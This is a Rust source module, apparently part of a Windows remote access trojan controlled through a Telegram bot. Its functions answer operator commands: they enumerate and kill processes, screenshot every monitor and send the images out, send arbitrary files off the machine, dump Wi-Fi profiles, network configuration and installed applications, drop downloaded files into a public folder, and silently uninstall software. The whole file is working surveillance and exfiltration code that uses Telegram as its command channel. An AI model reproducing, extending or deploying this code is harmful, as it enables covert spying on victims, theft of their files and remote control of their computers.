use std::process::Command;
use std::fs;
use std::path::Path;
use std::collections::HashMap;
use reqwest::blocking::Client;
use crate::telegram::{send_message, send_file, escape_html};
use crate::config;
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS
};
use windows::Win32::Foundation::CloseHandle;

// grouped process list — no duplicates, sorted by count
pub fn ps(client: &Client) {
    let mut procs: HashMap<String, Vec<u32>> = HashMap::new();
    unsafe {
        let snap = match CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) {
            Ok(s) => s,
            Err(_) => { send_message(client, "<b>Error</b>\n<pre>snapshot failed</pre>"); return; }
        };
        let mut pe = PROCESSENTRY32W {
            dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        if Process32FirstW(snap, &mut pe).is_err() {
            let _ = CloseHandle(snap).ok();
            send_message(client, "<b>Error</b>\n<pre>enum failed</pre>");
            return;
        }
        loop {
            let name: String = pe.szExeFile.iter()
                .take_while(|&&c| c != 0)
                .map(|&c| char::from_u32(c as u32).unwrap_or('?'))
                .collect();
            procs.entry(name).or_default().push(pe.th32ProcessID);
            if Process32NextW(snap, &mut pe).is_err() { break; }
        }
        let _ = CloseHandle(snap).ok();
    }
    // sort by count descending
    let mut sorted: Vec<_> = procs.into_iter().collect();
    sorted.sort_by(|a, b| b.1.len().cmp(&a.1.len()));
    let mut result = String::new();
    for (name, pids) in &sorted {
        if pids.len() == 1 {
            result.push_str(&format!("{} (pid={})\n", name, pids[0]));
        } else {
            let pids_str: Vec<String> = pids.iter().take(5).map(|p| p.to_string()).collect();
            result.push_str(&format!("{} x{} [{}]\n", name, pids.len(), pids_str.join(",")));
        }
        if result.len() > 3800 { break; }
    }
    send_message(client, &format!("<b>Processes ({})</b>\n<pre>{}</pre>", sorted.len(), escape_html(&result)));
}

pub fn killpid(client: &Client, args: &str) {
    if args.is_empty() { return send_message(client, "<b>Error:</b> <pre>Usage: #kp &lt;pid&gt;</pre>"); }
    let out = Command::new("cmd.exe").args(["/C", "taskkill", "/F", "/PID", args]).output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let e = String::from_utf8_lossy(&o.stderr);
            send_message(client, &format!("<b>Kill {}</b>\n<pre>{}{}</pre>", escape_html(args), escape_html(&s), escape_html(&e)));
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn screenshot(client: &Client) {
    send_message(client, "<b>Screenshot</b>\n<pre>capturing...</pre>");
    let monitors = screenshots::Screen::all().unwrap_or_default();
    if monitors.is_empty() { return send_message(client, "<b>Error</b>\n<pre>no monitors</pre>"); }
    let mut sent = 0;
    for (i, monitor) in monitors.iter().enumerate() {
        let img = match monitor.capture() { Ok(i) => i, Err(_) => continue };
        let path = format!("C:\\Windows\\Temp\\scr_{}.png", i);
        let _ = img.save(&path);
        if Path::new(&path).exists() {
            send_file(client, &path);
            let _ = fs::remove_file(&path);
            sent += 1;
        }
    }
    if sent == 0 { send_message(client, "<b>Error</b>\n<pre>capture failed</pre>"); }
}

pub fn download(client: &Client, args: &str) {
    if args.is_empty() { return send_message(client, "<b>Error:</b> <pre>Usage: #d &lt;path&gt;</pre>"); }
    let path = args.trim();
    if !Path::new(path).exists() {
        return send_message(client, &format!("<b>Error</b>\n<pre>not found: {}</pre>", escape_html(path)));
    }
    if let Ok(meta) = fs::metadata(path) {
        if meta.len() > 50 * 1024 * 1024 {
            return send_message(client, "<b>Error</b>\n<pre>&gt;50MB TG limit</pre>");
        }
    }
    send_file(client, path);
}

pub fn wifi(client: &Client) {
    let out = Command::new("cmd.exe").args(["/C", "netsh wlan show profiles"]).output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let t: String = s.chars().take(3500).collect();
            send_message(client, &format!("<b>WiFi:</b>\n<pre>{}</pre>", escape_html(&t)));
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn ipinfo(client: &Client) {
    let out = Command::new("cmd.exe").args(["/C", "ipconfig /all"]).output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let t: String = s.chars().take(3500).collect();
            send_message(client, &format!("<b>IP:</b>\n<pre>{}</pre>", escape_html(&t)));
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn upload(client: &Client, file_id: &str, file_name: &str) {
    let base = crate::telegram::api::bot_token_url();
    let url = format!("{}{}/getFile?file_id={}", base, config::bot_token(), file_id);
    let resp = client.get(&url).send();
    let file_path = match resp {
        Ok(r) => {
            let v: serde_json::Value = match r.json() { Ok(v) => v, Err(_) => return };
            v["result"]["file_path"].as_str().unwrap_or("").to_string()
        }
        Err(_) => return,
    };
    if file_path.is_empty() { return send_message(client, "<b>Error</b>\n<pre>getFile failed</pre>"); }
    let dl_url = format!("{}{}/{}", base, config::bot_token(), file_path);
    let safe_name = Path::new(file_name).file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "uploaded.bin".into());
    let target = format!("C:\\Users\\Public\\{}", safe_name);
    let resp = client.get(&dl_url).send();
    match resp {
        Ok(r) => {
            if let Ok(bytes) = r.bytes() {
                if fs::write(&target, &bytes).is_ok() {
                    return send_message(client, &format!("<b>Upload</b>\n<pre>{}</pre>", escape_html(&target)));
                }
            }
            send_message(client, "<b>Error</b>\n<pre>write failed</pre>");
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn list_apps(client: &Client) {
    let out = Command::new("cmd.exe").args(["/C", "wmic product get name,version 2>nul"]).output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let t: String = s.chars().take(3800).collect();
            send_message(client, &format!("<b>Apps:</b>\n<pre>{}</pre>", escape_html(&t)));
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn uninstall_app(client: &Client, args: &str) {
    if args.is_empty() { return send_message(client, "<b>Error</b>\n<pre>Usage: #uninstall &lt;name&gt;</pre>"); }
    let cmd = format!("winget uninstall --name \"{}\" --silent --accept-source-agreements", args);
    let out = Command::new("cmd.exe").args(["/C", &cmd]).output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            send_message(client, &format!("<b>Uninstall:</b>\n<pre>{}</pre>", escape_html(&s)));
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}
